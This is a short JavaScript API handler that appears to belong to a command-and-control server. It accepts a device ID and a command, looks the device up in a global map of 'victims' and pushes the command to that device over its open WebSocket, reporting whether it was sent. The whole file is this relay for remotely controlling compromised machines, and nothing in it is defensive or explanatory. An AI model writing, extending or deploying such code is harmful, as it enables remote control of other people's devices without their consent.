// api/command.js
export default function handler(req, res) {
  if (req.method !== 'POST') {
    return res.status(405).json({ error: 'Method Not Allowed' });
  }
  
  const { deviceId, command } = req.body;
  const victims = global.__victims || new Map();
  const victim = victims.get(deviceId);
  
  if (victim && victim.ws && victim.ws.readyState === 1) {
    victim.ws.send(JSON.stringify({ type: 'command', command }));
    res.status(200).json({ status: 'sent' });
  } else {
    res.status(200).json({ status: 'offline' });
  }
}
